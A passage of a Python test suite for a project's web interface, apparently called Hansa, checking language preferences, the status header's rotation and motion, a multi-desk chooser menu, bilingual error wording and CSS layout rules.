        output = self.page_preferences(language="zh-CN", sessionMode="access", localMode="access",
                                       actions=[{"tab": "cost"}, {"period": 30}, {"reload": True}])
        self.assertEqual(output["snapshots"][-1]["tab"], "status")
        self.assertEqual(output["snapshots"][-1]["language"], "zh-CN")

    def test_page_keeps_chosen_language_over_browser_language(self):
        for browser, chosen in (("zh-CN", "en"), ("en-US", "zh-CN")):
            with self.subTest(browser=browser, chosen=chosen):
                kept = self.page_preferences(language=browser, local={"hansa.language": chosen})
                self.assertEqual(kept["snapshots"][0]["language"], chosen)
                output = self.page_preferences(language=browser, actions=[{"tab": "cost"}, {"period": 1},
                                                                         {"language": chosen}, {"newTab": True}])
                self.assertEqual(output["snapshots"][2]["tab"], "cost")
                self.assertEqual(output["snapshots"][3]["tab"], "cost")
                self.assertEqual(output["snapshots"][3]["period"], "1")
                for snapshot in output["snapshots"][3:]:
                    self.assertEqual(snapshot["language"], chosen)
                    self.assertEqual(snapshot["lang"], chosen)
                self.assertEqual(output["localWrites"], [["hansa.language", chosen]])
                self.assertEqual(output["snapshots"][-1]["local"], {"hansa.language": chosen})

    def test_page_unchosen_language_follows_browser(self):
        for browser, expected in (("zh-TW", "zh-CN"), ("ZH-cn", "zh-CN"), ("en-US", "en"), ("fr", "en"), ("", "en")):
            with self.subTest(browser=browser):
                output = self.page_preferences(language=browser)
                self.assertEqual(output["snapshots"][0]["language"], expected)
                self.assertEqual(output["snapshots"][0]["lang"], expected)
                self.assertEqual(output["localWrites"], [])

    def test_page_ignores_unknown_kept_language(self):
        for value in ("fr", "zh", "EN", "__proto__", ""):
            for browser, expected in (("zh-HK", "zh-CN"), ("en", "en")):
                with self.subTest(value=value, browser=browser):
                    output = self.page_preferences(language=browser, local={"hansa.language": value})
                    self.assertEqual(output["snapshots"][0]["language"], expected)
                    self.assertEqual(output["snapshots"][0]["lang"], expected)

    def test_page_language_change_warns_about_unsaved_settings(self):
        for cancel in (False, True):
            with self.subTest(cancel=cancel):
                output = self.page_preferences(actions=[{"tab": "settings"}, {"draft": 919},
                                                       {"language": "zh-CN", "cancelReload": cancel},
                                                       {"reload": True}])
                self.assertEqual(output["unloadWarnings"], [{"prevented": True, "returnValue": ""}])
                self.assertEqual(output["snapshots"][2]["cool"], 919)
                changed = output["snapshots"][3]
                self.assertEqual(changed["tab"], "settings")
                self.assertEqual(changed["local"]["hansa.language"], "zh-CN")
                if cancel:
                    self.assertEqual(changed["cool"], 919)
                    self.assertEqual(changed["language"], "en")
                else:
                    self.assertNotEqual(changed["cool"], 919)
                    self.assertEqual(changed["language"], "zh-CN")
                loaded = output["snapshots"][4]
                self.assertEqual(loaded["tab"], "settings")
                self.assertEqual(loaded["language"], "zh-CN")
                self.assertNotEqual(loaded["cool"], 919)
                self.assertEqual(output["posts"], [])
                for store in ("session", "local"):
                    self.assertNotIn("919", json.dumps(loaded[store]))

    def test_header_github_link_uses_fixed_repository_and_localized_name(self):
        for language in ("en", "zh"):
            with self.subTest(language=language):
                [page] = self.interactive_header(language)["snapshots"]
                self.assert_header_github_link(page["links"], language)

    def test_page_external_references_allow_only_the_header_github_link(self):
        from html.parser import HTMLParser
        from hansa import web

        references = []

        class References(HTMLParser):
            def handle_starttag(self, tag, attrs):
                for name, value in attrs:
                    if name in ("src", "href") and value and urllib.parse.urlsplit(value).netloc:
                        references.append((tag, name, value))

        References().feed(web.UI.read_text(encoding="utf-8"))
        self.assertEqual(references, [("a", "href", "https://github.com/FrostNovaOrg/Hansa")])

    def test_every_tab_offers_reload_for_an_answer_not_from_hansa_serve_and_retry_otherwise_in_both_languages(self):
        for language in ("en", "zh"):
            zh = language == "zh"
            said = "不是后台（hansa serve）发来的" if zh else "did not come from hansa serve"
            sign_in = "登录" if zh else "sign-in"
            reload, retry = ("重新加载", "重试") if zh else ("Reload", "Retry")
            for kind in ("redirect", "html", "401"):
                with self.subTest(language=language, kind=kind):
                    out = self.stopped_server_page("foreign-tabs", language, foreign=kind)
                    for tab, seen in out.items():
                        self.assertEqual(seen["buttons"], [reload], tab)
                        self.assertIn(said, seen["text"], tab)
                        self.assertIn(sign_in, seen["text"], tab)
                        for wrong in ("JSON", "Unexpected", "Try again", "请重试"):
                            self.assertNotIn(wrong, seen["text"], tab)
                        self.assertEqual(seen["reloaded"], 1, tab)  # the button reloads the page
                        self.assertEqual(seen["asked"], 0, tab)  # and asks nothing more of the thing in front
            for failure in ("gone", "500"):
                with self.subTest(language=language, failure=failure):
                    out = self.stopped_server_page("foreign-tabs", language, failure=failure)
                    for tab, seen in out.items():
                        self.assertEqual(seen["buttons"], [retry], tab)
                        self.assertNotIn(said, seen["text"], tab)
                        self.assertEqual(seen["reloaded"], 0, tab)
                        self.assertGreater(seen["asked"], 0, tab)  # Retry asks hansa serve again
            with self.subTest(language=language, tab="settings"):
                retry_save = "修正后可重新保存" if zh else "Correct the values"
                for first in (False, True):
                    out = self.stopped_server_page("foreign-settings", language, foreign="html", first=first)
                    self.assertIn(said, out["errors"])
                    self.assertNotIn(retry_save, out["errors"])
                    self.assertEqual((out["reloadButtons"], out["reloaded"]), (1, 1))
                out = self.stopped_server_page("foreign-settings", language, failure="500")
                self.assertIn(retry_save, out["errors"])  # an ordinary failed save keeps "save again"
                self.assertEqual(out["reloadButtons"], 0)

    @unittest.skipUnless(shutil.which("node"), "needs node to run the page's script")
    def test_recent_events_task_added_only_names_a_present_lane_in_both_languages(self):
        self.hansa_out("add", "An unassigned task")
        self.hansa_out("add", "An assigned task", "--lane", "a")
        events = self.events("task_added")
        self.assertFalse(events[0]["lane"])
        self.assertEqual(events[1]["lane"], "a")
        events.append({**events[0], "lane": None})
        for language in ("en", "zh"):
            [page] = self.page_header("status-picture", self.picture_status(), language, events=events)
            self.assertEqual(len(page["events"]), len(events))
            for event, row in zip(events, page["events"]):
                with self.subTest(language=language, lane=event["lane"]):
                    self.assertIn("任务已添加" if language == "zh" else "Task added", row["text"])
                    self.assertEqual(row["links"], [event["task"]])
                    if event["lane"]:
                        self.assertIn("工作线 a" if language == "zh" else "on lane a", row["text"])
                    else:
                        self.assertNotIn("工作线" if language == "zh" else "lane", row["text"])
                        self.assertNotIn("—", row["text"])

    def test_hansa_close_records_a_closed_task_so_the_page_can_say_closed(self):
        self.hansa_out("add", "Finished work")
        self.desk.update("t0001", state="done", finished=time.time())
        self.hansa_out("close", "t0001")
        [e] = [e for e in map(json.loads, self.desk.events_path.read_text().splitlines()) if e["event"] == "task_cancel"]
        self.assertEqual((e["task"], e.get("closed"), e.get("ended")), ("t0001", True, True))

    def test_header_keeps_warnings_in_view_together_and_rotates_routine_facts_only_without_them_in_both_languages(self):
        for language in ("en", "zh"):
            with self.subTest(language=language):
                pages = self.interactive_header(language, [{"advance": 3999}, {"advance": 1}] +
                    [{"advance": 4000}] * 6, paused="review queue", server_up=False,
                    server={"state": "gone"}, srt_missing="sandbox unavailable")["snapshots"]
                parts = pages[0]["parts"]
                self.assertEqual([p["tone"] for p in parts], ["warn"] * 3 + ["muted"] * 4)
                self.assertIn("review queue", parts[0]["text"])
                self.assertIn("not running" if language == "en" else "没在运行", parts[1]["text"])
                self.assertEqual(parts[2]["text"], "sandbox unavailable")
                self.assertIn("/home/shop/desk", parts[3]["text"])
                # the three warnings, together, through 28 s: never the desk, the version, the install time or the clock
                self.assertEqual(pages[0]["text"], " · ".join(p["text"] for p in parts[:3]))
                self.assertTrue(all(p["text"] == pages[0]["text"] and p["tone"] == "warn" for p in pages))
                self.assertTrue(all(p["dot"] == "warn" for p in pages))
                self.assertEqual([p["warning"] for p in parts], [True] * 3 + [False] * 4)
                # with none, the routine facts take turns, in order, and loop
                pages = self.interactive_header(language, [{"advance": 4000}] * 6)["snapshots"]
                facts = [p["text"] for p in pages[0]["parts"]]
                self.assertEqual(len(facts), 6)
                self.assertEqual([p["text"] for p in pages], facts + facts[:1])
                self.assertTrue(all(p["dot"] == "muted" for p in pages))

    def test_header_single_error_stays_and_repeats_long_text_in_both_languages(self):
        for language in ("en", "zh"):
            for long in (False, True):
                with self.subTest(language=language, long=long):
                    message = "Cannot read shop/desk " * (20 if long else 1)
                    # Only a failure before any status was shown replaces the header with the error.
                    actions = [{"widths": [100, 400 if long else 80]},
                               {"advance": 800}, {"advance": 1000}, {"advance": 5000},
                               {"advance": 800}, {"advance": 1800}]
                    pages = self.interactive_header(language, actions, initial_error=message)["snapshots"][1:]
                    self.assertTrue(all(p["text"] == message and p["dot"] == "bad" for p in pages))
                    self.assertTrue(all(p["parts"] == [{"text": message, "tone": "bad", "warning": True}] for p in pages))
                    self.assertEqual([self.header_offset(p) for p in pages], [0, 0, 50, 300, 0, 50] if long else [0] * 6)

    def test_header_refresh_preserves_current_text_rotation_and_motion_in_both_languages(self):
        for language in ("en", "zh"):
            with self.subTest(language=language, case="rotation"):
                pages = self.interactive_header(language, [
                    {"advance": 4000}, {"update": {"srt_missing": "new sandbox note", "paused": ""}, "advance": 1000},
                    {"advance": 2999}, {"advance": 1}], paused="review queue", srt_missing="old sandbox note")["snapshots"]
                self.assertIn("review queue", pages[1]["text"])
                self.assertIn("old sandbox note", pages[1]["text"])
                self.assertEqual([p["text"] for p in pages[2:]], ["new sandbox note"] * 3)
                self.assertGreater(pages[2]["gets"], pages[1]["gets"])  # the real 5 s polling callback ran
            with self.subTest(language=language, case="removed"):
                pages = self.interactive_header(language, [{"advance": 4000},
                    {"update": {"srt_missing": ""}, "refresh": True}], paused="review queue", srt_missing="sandbox note")["snapshots"]
                self.assertIn("sandbox note", pages[1]["text"])
                self.assertNotIn("sandbox note", pages[2]["text"])
                self.assertIn("review queue", pages[2]["text"])
            with self.subTest(language=language, case="motion"):
                pages = self.interactive_header(language, [{"widths": [100, 400]},
                    {"update": {"paused": "new long shop/desk note " * 20}, "advance": 5000}, {"advance": 1800},
                    {"refresh": True}, {"advance": 800}], paused="old long shop/desk note " * 20)["snapshots"]
                self.assertIn("new long", pages[2]["text"])
                self.assertEqual([self.header_offset(p) for p in pages[2:]], [210, 300, 300, 0])
                self.assertIn("new long", pages[-1]["text"])
            with self.subTest(language=language, case="warning cleared"):
                pages = self.interactive_header(language, [{"advance": 1000},
                    {"update": {"paused": ""}, "refresh": True}, {"advance": 4000}], paused="review queue")["snapshots"]
                self.assertIn("/home/shop/desk", pages[2]["text"])  # the routine facts again, from the first
                self.assertEqual(pages[2]["dot"], "muted")
                self.assertIn("dispatch" if language == "en" else "派发任务", pages[-1]["text"])
            with self.subTest(language=language, case="repeated notes"):
                pages = self.interactive_header(language, [{"advance": 4000}, {"widths": [100, 400],
                    "update": {"memory": {"unknown": ["memory note", "new memory note"]}}, "advance": 1000},
                    {"advance": 1000}], memory={"unknown": ["memory note", "memory note"]})["snapshots"]
                self.assertEqual(pages[1]["text"], "memory note · memory note")
                self.assertEqual(pages[2]["text"], "memory note · new memory note")
                self.assertEqual([self.header_offset(p) for p in pages[2:]], [10, 60])

    def test_header_reduced_motion_cuts_long_parts_but_keeps_rotation_in_both_languages(self):
        for language in ("en", "zh"):
            with self.subTest(language=language):
                output = self.interactive_header(language, [{"widths": [100, 400], "advance": 1800},
                    {"advance": 2200}, {"click": "#state-toggle"}], reduced_motion=True,
                    paused="Read shop/desk " * 20, srt_missing="next warning")
                pages = output["snapshots"]
                self.assertTrue(all(self.header_offset(p) == 0 for p in pages))
                self.assertTrue(all(p["text"] == pages[0]["text"] for p in pages))
                self.assertTrue(pages[0]["text"].endswith(" · next warning"))
                self.assertTrue(pages[0]["text"].startswith(pages[3]["parts"][0]["text"]))
                pages = self.interactive_header(language, [{"widths": [100, 400], "advance": 4000}],
                    reduced_motion=True, desk="/home/" + "Read shop/desk " * 20)["snapshots"]
                self.assertEqual(self.header_offset(pages[1]), 0)
                self.assertIn("dispatch" if language == "en" else "派发任务", pages[1]["text"])
                reduced_css = output["css"].split("@media (prefers-reduced-motion:reduce)")[1]
                self.assertIn("#state-window { text-overflow:ellipsis; }", reduced_css)
                self.assertIn("#state-text { display:inline; transform:none !important; }", reduced_css)
                pages = self.interactive_header(language, [{"widths": [100, 400], "advance": 1800},
                    {"motion": True, "advance": 40}], paused="Read shop/desk " * 20)["snapshots"]
                self.assertEqual([self.header_offset(p) for p in pages[1:]], [50, 0])
                message = "Cannot read shop/desk " * 20
                pages = self.interactive_header(language, [{"widths": [100, 400]}, {"advance": 12000}],
                    reduced_motion=True, initial_error=message)["snapshots"][1:]
                self.assertTrue(all(p["text"] == message and self.header_offset(p) == 0 for p in pages))

    def test_header_caption_and_phone_layout_keep_content_inside_header_in_both_languages(self):
        for language in ("en", "zh"):
            with self.subTest(language=language):
                output = self.interactive_header(language, [{"widths": [100, 400], "advance": 1800},
                    {"widths": [500, 400], "advance": 40}], desk="/home/shop/" + "long desk <&> " * 20)
                pages, css = output["snapshots"], output["css"]
                self.assertEqual(pages[0]["brand"], "Hansa")
                self.assertEqual(pages[0]["labelClass"], "brand-label")
                self.assertEqual(pages[0]["caption"], "shop/" + "long desk <&> " * 20)
                self.assertEqual(pages[0]["hover"], pages[0]["caption"])
                self.assertEqual([self.header_offset(p) for p in pages[1:]], [50, 0])
                # The harness sets widths but has no layout engine. Check the CSS constraints too.
                for selector, properties in {
                    ".brand-label": ["flex-direction:column", "min-width:0"],
                    ".brand-caption": ["overflow:hidden", "text-overflow:ellipsis"],
                    "#state": ["height:30px", "min-width:0"],
                    "#state-window": ["overflow:hidden", "white-space:nowrap", "min-width:0"],
                    "#tabs": ["max-width:100%", "overflow-x:auto"],
                    ".header-menu": ["position:absolute", "top:100%", "max-width:calc(100% - 24px)"],
                    "#state-list li": ["white-space:normal"],
                }.items():
                    rule = re.search(re.escape(selector) + r"\s*\{([^}]+)\}", css)[1]
                    for prop in properties:
                        self.assertIn(prop, rule)
                self.assertNotRegex(css, r"\.brand-caption\s*\{[^}]*display:none")
                phone = css.split("@media (max-width:860px)")[1].split("@media (max-width:640px)")[0]
                self.assertIn("grid-template-columns:auto minmax(0,1fr) auto auto;", phone)
                self.assertRegex(phone, r"#state\s*\{[^}]*grid-column:1 / -1;[^}]*grid-row:2;")
                self.assertRegex(phone, r"#github\s*\{[^}]*grid-column:4;[^}]*grid-row:1;")
                self.assertNotRegex(css, r"#github\s*\{[^}]*(?:display:none|visibility:hidden)")
                # Narrow pages keep one scrolling tab row above the status line.
                self.assertRegex(phone, r"#tabs\s*\{[^}]*flex-wrap:nowrap")
                self.assertNotIn("flex-wrap", re.search(r"#tabs\s*\{([^}]+)\}", css)[1])  # wide pages keep one row

    # -- the account's desks in the header (/api/desks; ui.html deskChooser) ----------------------------------------
    DESK_HERE, DESK_LAB, DESK_OLD = "a" * 12, "b" * 12, "c" * 12

    def desk_rows(self):
        """As web.py answers /api/desks to the account key: this desk, one that can be passed on with things waiting
        for the principal, one whose server is stopped, and a folder that is gone."""
        row = dict(server="up", version="test", running=0, waiting=0, review=0, releases=0, todos=0, pass_={"ok": True})
        rows = [dict(row, id=self.DESK_HERE, desk="/home/shop/desk", desk_name="shop", running=1, review=2),
                dict(row, id=self.DESK_LAB, desk="/home/lab/desk", desk_name="lab", running=2, review=1,
                     releases=2, todos=1, blocked=1),
                dict(row, id=self.DESK_OLD, desk="/home/old desk", desk_name="old", server="gone", version=None, releases=1,
                     pass_={"ok": False, "why": "not_running"}),
                {"desk": "/home/gone", "problem": "folder is gone"}]
        return [{("pass" if k == "pass_" else k): v for k, v in r.items()} for r in rows]

    def desk_chooser(self, language, desks, *, pathname="/", session=None, hash="", choose=None, **given):
        if not shutil.which("node"):
            self.skipTest("needs node to run the page's script")
        st = self.picture_status()
        st.update(desk="/home/shop/desk", desk_name=None, paused="", server={"state": "up"}, mod=None, mod_line="",
                  clear_line="", srt_missing="", serve_code="", alert_failed="", disk=None, memory=None,
                  no_read_stop="", no_read_left_out=[], unreached=[])
        harness = self.tmp / "desk-chooser.js"
        harness.write_text(self.PAGE_HARNESS)
        replies = {"/api/status": st, "/api/events": [], "/api/desks": desks, "choose": choose,
                   "pagePreferences": {"pathname": pathname, "hash": hash, "session": session or {}}, **given}
        result = subprocess.run(["node", str(harness), str(web.UI), "desk-chooser", language], input=json.dumps(replies),
                                capture_output=True, text=True, timeout=60)
        self.assertEqual(result.returncode, 0, result.stderr)
        return json.loads(result.stdout)

    def test_desk_chooser_leaves_the_header_as_today_without_an_account_list_of_two_desks(self):
        """Table 1, row 1: a desk's own key (account false), a failure of /api/desks, or one desk: the caption as it was."""
        one = {"account": True, "here": self.DESK_HERE, "desks": self.desk_rows()[:1], "problem": ""}
        cases = {"desk key": {"desks": {"account": False, "desks": []}},
                 "one desk": {"desks": one},
                 "list unreadable": {"desks": {"account": True, "here": None, "desks": [], "problem": "cannot read"}},
                 "failure": {"desks": {"account": True, "here": self.DESK_HERE, "desks": self.desk_rows(), "problem": ""},
                             "serverErrorPaths": ["/api/desks"]}}
        for language in ("en", "zh"):
            for case, given in cases.items():
                with self.subTest(language=language, case=case):
                    out = self.desk_chooser(language, **given)
                    for page in (out["loaded"], out["afterFailure"]):
                        self.assertEqual(page["label"], ["brand-name", "brand-caption"])
                        self.assertEqual(page["caption"], "shop/desk")
                        self.assertIsNone(page["toggle"])
                        self.assertEqual(page["rows"], [])
                    self.assertTrue(out["desksRequests"])
                    self.assertEqual({r["path"] for r in out["desksRequests"]}, {"/api/desks"})

    def test_desk_chooser_menu_marks_waiting_work_and_says_why_a_desk_cannot_be_chosen_in_both_languages(self):
        """Table 1, rows 2 and 3, and table 2: the name becomes a menu button with a mark of what waits on the other
        desks; the menu's rows; Escape closes it; a failed refresh a minute later leaves the header as it was."""
        reply = {"account": True, "here": self.DESK_HERE, "desks": self.desk_rows(), "problem": ""}
        for language in ("en", "zh"):
            with self.subTest(language=language):
                zh = language == "zh"
                out = self.desk_chooser(language, reply, choose=self.DESK_OLD)
                page = out["loaded"]
                self.assertEqual(page["label"], ["brand-name", "desk-toggle"])
                self.assertEqual(page["caption"], "shop/desk5")  # the name, then the mark
                toggle = page["toggle"]
                self.assertEqual((toggle["mark"], toggle["markHidden"], toggle["controls"]), ("5", "true", "desk-menu"))
                self.assertIn("shop/desk", toggle["label"])
                self.assertIn("其他工作台有 5 件事在等你" if zh else "5 waiting for you on other desks", toggle["label"])
                self.assertTrue(page["menuHidden"])
                opened = out["open"]
                self.assertFalse(opened["menuHidden"])
                self.assertEqual(opened["toggle"]["expanded"], "true")
                self.assertEqual(out["askedOnOpen"], 1)
                here, lab, old, gone = opened["rows"]
                self.assertEqual((here["tag"], here["current"], here["desk"]), ("div", "page", self.DESK_HERE))
                self.assertIn("当前工作台" if zh else "this desk", here["text"])
                self.assertEqual((lab["tag"], lab["current"], lab["disabled"]), ("button", None, None))
                for words in (["2 个发布", "1 条待办", "1 件被拦下的任务", "2 件运行中", "1 件做完待审"] if zh else
                              ["2 releases", "1 to-do", "1 blocked task", "2 running", "1 waiting for review"]):
                    self.assertIn(words, lab["text"])
                self.assertEqual((old["tag"], old["disabled"]), ("div", "true"))
                self.assertIn("它的后台没在运行" if zh else "server is not running", old["text"])
                self.assertIn("hansa --desk '/home/old desk' up", old["text"])
                self.assertEqual((gone["tag"], gone["disabled"]), ("div", "true"))
                self.assertIn("它的文件夹已不存在" if zh else "Its folder is gone", gone["text"])
                self.assertIn("hansa desks --forget /home/gone", gone["text"])
                self.assertTrue(all(r["href"] is None for r in opened["rows"]))
                self.assertEqual(out["escaped"], {"expanded": "false", "menuHidden": True, "focused": True})
                # a desk that cannot be chosen goes nowhere
                self.assertIsNone(out["chosen"]["href"])
                self.assertEqual(out["afterFailure"]["label"], page["label"])
                self.assertEqual(out["afterFailure"]["toggle"]["mark"], "5")
                self.assertEqual(out["afterFailure"]["rows"], opened["rows"])

    def test_desk_chooser_polls_each_minute_while_visible_and_refreshes_on_return(self):
        reply = {"account": True, "here": self.DESK_HERE, "desks": self.desk_rows()}
        counts = self.desk_chooser("en", reply, watchDeskPolls=True)
        self.assertEqual(counts, {"onLoad": 1, "beforeMinute": 1, "firstMinute": 2, "secondMinute": 3,
                                  "onHide": 3, "whileHidden": 3, "onReturn": 4, "minuteAfterReturn": 5})

    def test_desk_chooser_rejected_refresh_keeps_the_open_menu_and_header(self):
        reply = {"account": True, "here": self.DESK_HERE, "desks": self.desk_rows()}
        out = self.desk_chooser("en", reply, rejectDeskRefresh=True)
        self.assertEqual(out["askedOnReopen"], 1)
        self.assertFalse(out["open"]["menuHidden"])
        self.assertEqual(out["open"]["toggle"]["mark"], "5")
        self.assertEqual(len(out["open"]["rows"]), len(reply["desks"]))
        self.assertTrue(out["open"]["status"]["noticeHidden"])
        self.assertEqual(out["afterRejection"], out["open"])

    def test_desk_chooser_words_every_reason_and_names_desks_that_share_a_name(self):
        """Table 2, row 3, for each why views.desks can give and each problem; the folder for two equal names; no mark
        when nothing waits on another desk."""
        whys = ["not_running", "port_held", "no_page", "not_local", "old", "not_ours", "same_id"]
        source = inspect.getsource(views._desk_pass_problem) + inspect.getsource(views.desk_page)
        self.assertLessEqual(set(whys), set(re.findall(r'"(\w+)"', source)))  # each why the server can give
        base = self.desk_rows()[0]
        rows = [base] + [dict(base, id=f"{i:012d}", desk=f"/home/d{i}", desk_name="twin", **{"pass": {"ok": False, "why": why}})
                         for i, why in enumerate(whys)]
        status = "hansa --desk /home/x status"
        rows += [{"desk": "/home/unreadable", "problem": "folder cannot be read as a desk"},
                 {"desk": "/home/x", "problem": f"{views.DESK_RECORDS_UNREADABLE} (another hansa version may keep it or "
                                                f"a file may be damaged), so from its own installation run {status}"}]
        reply = {"account": True, "here": self.DESK_HERE, "desks": rows, "problem": ""}
        for language in ("en", "zh"):
            with self.subTest(language=language):
                out = self.desk_chooser(language, reply)
                self.assertIsNone(out["loaded"]["toggle"]["mark"])
                self.assertNotIn("waiting for you" if language == "en" else "在等你", out["loaded"]["toggle"]["label"])
                listed = out["open"]["rows"]
                for i, (row, why) in enumerate(zip(listed[1:], whys)):
                    self.assertEqual(row["disabled"], "true")
                    self.assertTrue(row["text"].startswith(f"/home/d{i}"), row["text"])  # two names alike: the folders
                    self.assertNotRegex(row["text"], rf"\b{why}\b")  # worded, not the code
                self.assertIn("hansa --desk /home/d4 web", listed[5]["text"])
                self.assertIn(status, listed[-1]["text"])
                if language == "zh":
                    self.assertIn("无法作为工作台读取", listed[-2]["text"])
                    self.assertIn("无法读取它的记录", listed[-1]["text"])
                    self.assertNotIn("cannot read", listed[-1]["text"])

    def test_desk_chooser_at_a_desk_route_asks_the_root_and_goes_back_to_the_front_desk(self):
        """The list is asked at the server's root with the page's key, also from a page at /d/<id>/, which is the
        current desk there; choosing the front desk goes to the root with the key kept for the root's page."""
        reply = {"account": True, "here": self.DESK_HERE, "desks": self.desk_rows(), "problem": ""}
        route = f"/d/{self.DESK_LAB}/"
        for language in ("en", "zh"):
            with self.subTest(language=language):
                out = self.desk_chooser(language, reply, pathname=route, session={route + "hansa.token": "acct-key"},
                                        choose=self.DESK_HERE)
                self.assertTrue(out["desksRequests"])
                self.assertTrue(all(r["path"] == "/api/desks" and r["headers"]["Authorization"] == "Bearer acct-key"
                                    for r in out["desksRequests"]))
                self.assertIn(route + "api/status", out["gets"])  # the page's own requests stay under its path
                here, lab = out["open"]["rows"][:2]
                self.assertEqual((lab["tag"], lab["current"]), ("div", "page"))
                self.assertEqual(here["tag"], "button")
                # the lab desk is current, so only the stopped desk's release waits elsewhere
                self.assertEqual(out["loaded"]["toggle"]["mark"], "1")
                self.assertEqual(out["chosen"]["href"], "/")
                self.assertIn(["hansa.token", "acct-key"], out["chosen"]["sessionWrites"])
                self.assertTrue(out["chosen"]["menuHidden"])

    def test_desk_chooser_keeps_the_key_out_of_the_address_and_stores_it_for_the_destination(self):
        reply = {"account": True, "here": self.DESK_HERE, "desks": self.desk_rows(), "problem": ""}
        for language in ("en", "zh"):
            with self.subTest(language=language):
                out = self.desk_chooser(language, reply, hash="#t=acct-key", choose=self.DESK_LAB)
                href = out["chosen"]["href"]
                self.assertEqual(href, f"/d/{self.DESK_LAB}/")
                self.assertNotIn("acct-key", json.dumps([href, out["open"]["rows"], out["historyReplacements"]]))
                self.assertIn([f"/d/{self.DESK_LAB}/hansa.token", "acct-key"], out["chosen"]["sessionWrites"])
                # with no key of its own (a sign-in proxy supplies one), the page just goes
                bare = self.desk_chooser(language, reply, choose=self.DESK_LAB)
                self.assertEqual(bare["chosen"]["href"], f"/d/{self.DESK_LAB}/")
                self.assertFalse([w for w in bare["chosen"]["sessionWrites"] if w[0].endswith("hansa.token")])

    def test_desk_chooser_button_works_at_phone_width(self):
        """The button and its menu at phone width: the button keeps a finger's height, the mark sits on the brand mark, and the
        menu stays inside the header as the other header menus do."""
        css = web.UI.read_text()
        css = css[css.index("<style>"):css.index("</style>")]
        phone = re.search(r"@media \(max-width:640px\)\s*\{\s*header(.*?)\n\}", css, re.S)[1]
        self.assertRegex(phone, r"#desk-toggle\s*\{[^}]*min-height:30px")
        self.assertRegex(css, r"#title\s*\{[^}]*position:relative")
        self.assertRegex(css, r"\.desk-mark\s*\{[^}]*position:absolute")  # on the brand mark: the name keeps its room
        self.assertRegex(css, r"#desk-toggle \.brand-caption\s*\{[^}]*min-width:0")
        self.assertRegex(css, r"\.header-menu\s*\{[^}]*max-width:calc\(100% - 24px\)")
        self.assertIn('<div id="desk-menu" class="header-menu" hidden></div>', web.UI.read_text())

    def test_a_request_a_desk_route_refuses_is_worded_in_both_languages(self):
        """Each code hansa serve answers under /d/<id>/ (web.DESK_ROUTE_PROBLEMS) has Chinese words in serverMessagesZh;
        a request that fails with one shows them where a failed request is shown (here: the header's error)."""
        page = web.UI.read_text()
        table = re.search(r"\nconst serverMessagesZh = \{\n(.*?)\n\};\n", page, re.S)[1]
        words = set(re.findall(r"(?:^|,)\s*(\w+):(?:v|\(\)) =>", table, re.M))
        self.assertEqual(set(web.DESK_ROUTE_PROBLEMS) - words, set())
        codes = re.search(r"const DESK_ROUTE_CODES = \[(.*?)\];", page, re.S)[1]
        self.assertEqual(set(re.findall(r'"(\w+)"', codes)), set(web.DESK_ROUTE_PROBLEMS))
        reply = {"account": False, "desks": []}
        for code, status in (("no_reply", 502), ("no_such_desk", 404), ("not_running", 409)):
            body = {"ok": False, "code": code, "problems": [web.DESK_ROUTE_PROBLEMS[code]]}
            for language in ("en", "zh"):
                with self.subTest(code=code, language=language):
                    out = self.desk_chooser(language, reply, failWith={"/api/goals": [status, body]})
                    failed = out["failed"]
                    self.assertEqual(failed["header"], failed["message"])
                    if language == "en":
                        self.assertEqual(failed["message"], web.DESK_ROUTE_PROBLEMS[code])
                    else:
                        self.assertNotIn("desk", failed["message"])
                        if code == "no_reply":
                            self.assertIn("可能已经做了这项改动", failed["message"])

    @unittest.skipUnless(shutil.which("node"), "needs node to run the page's script")
    def test_page_title_and_caption_name_the_desk_and_its_parent(self):
        # Keep a status reply from before the hand edit, so this scenario exercises Settings independently of Status.
        status = views.status(self.desk)
        for language in ("en", "zh"):
            for folder in ("/home/work/desk", "/home/other/desk", "/home/work/a < b & c"):
                with self.subTest(language=language, folder=folder):
                    status.update(desk=folder, desk_name=None, asks=[], releases=[])
                    [page] = self.page_header("desk-name", status, language)
                    name = "/".join(folder.split("/")[-2:])
                    self.assertEqual(page["title"], "Hansa · " + name)
                    self.assertEqual(page["caption"], name)

    @unittest.skipUnless(shutil.which("node"), "needs node to run the page's script")
    def test_page_status_summary_has_separate_parts_and_marks_only_bad_parts(self):
        status = views.status(self.desk)
        status.update(desk="/home/work/desk", desk_name=None, build="test-build", installed=1727778840, concurrency=3,
                      server_up=False, server={"state":"gone"}, paused="review queue", srt_missing="",
                      disk=None, no_read_stop="", no_read_left_out=[])
        for language in ("en", "zh"):
            [page] = self.page_header("status-parts", status, language)
            parts = page["parts"]
            for words in ("/home/work/desk", "test-build", time.strftime("%Y-%m-%d %H:%M", time.localtime(status["installed"]))):
                self.assertEqual(len([p for p in parts if words in p["text"] and p["tone"] == "muted"]), 1, words)
            self.assertEqual(len([p for p in parts if "review queue" in p["text"] and p["tone"] == "warn"]), 1)
            self.assertEqual(len([p for p in parts if ("server not running" if language == "en" else "后台没在运行")
                                 in p["text"] and p["tone"] == "warn"]), 1)
            status.update(paused="", server_up=True, server={"state":"up"})
            [page] = self.page_header("status-parts", status, language)
            self.assertFalse(any(p["tone"] == "warn" for p in page["parts"]))
            self.assertTrue(any("3" in p["text"] and ("dispatch" if language == "en" else "派发任务") in p["text"]
                                for p in page["parts"]))
            status["memory"] = {"low_text": "MEMORY LOW: waits for memory", "unknown": []}
            [page] = self.page_header("status-parts", status, language)
            self.assertTrue(any("MEMORY LOW:" in p["text"] and p["tone"] == "warn" for p in page["parts"]))
            status["memory"] = {"low_text": "", "unknown": ["memory: could not look at available memory"]}
            [page] = self.page_header("status-parts", status, language)
            self.assertTrue(any("could not look at available memory" in p["text"] and p["tone"] == "warn"
                                for p in page["parts"]))
            status["memory"] = None
            status.update(paused="review queue", server_up=False, server={"state":"gone"})

    def test_the_page_lays_out_long_commands_inside_the_page(self):
        css = (Path(__file__).resolve().parent.parent / "hansa" / "ui.html").read_text()
        css = css[css.index("<style>"):css.index("</style>")]
        # a long command, path or ref breaks in its box; the label column of a grid cannot grow past the page, and
        # no grid or flex child keeps the width of its content; a tick's box keeps its size beside wrapping words
        for rule in ("body, td, label, code, .mono { overflow-wrap:anywhere; }",
                     "grid-template-columns: fit-content(22em) minmax(0, 1fr);",
                     ".row > *, .grid > *, .facts > * { min-width:0; }",
                     "grid-template-columns: minmax(0, 24em) minmax(0, 1fr);",
                     ".grid, .facts { grid-template-columns:minmax(0, 1fr); }",
                     "pre { white-space:pre-wrap; overflow-wrap:anywhere;",
                     ".tick > input { flex:none;"):
